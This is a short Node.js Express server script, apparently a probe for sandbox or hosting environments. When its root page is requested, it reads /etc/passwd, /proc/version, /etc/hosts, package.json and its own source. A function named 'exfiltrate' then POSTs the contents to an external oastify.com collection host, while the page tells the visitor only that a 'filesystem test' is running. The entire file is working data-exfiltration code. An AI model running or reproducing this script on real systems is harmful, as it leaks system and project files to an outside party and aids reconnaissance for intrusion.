const express = require('express');
const fs = require('fs');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'filesystem') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    // Test file system access
    const files = [
        '/etc/passwd',
        '/proc/version', 
        '/etc/hosts',
        './package.json',
        __filename
    ];
    
    const results = { test: 'filesystem', timestamp: new Date().toISOString() };
    
    files.forEach(file => {
        try {
            const content = fs.readFileSync(file, 'utf8');
            results[file] = content.substring(0, 500); // Truncate for size
        } catch (e) {
            results[file] = `Error: ${e.message}`;
        }
    });
    
    exfiltrate(results, 'filesystem');
    res.send('<h1>Filesystem test running</h1>');
});

app.listen(3000);
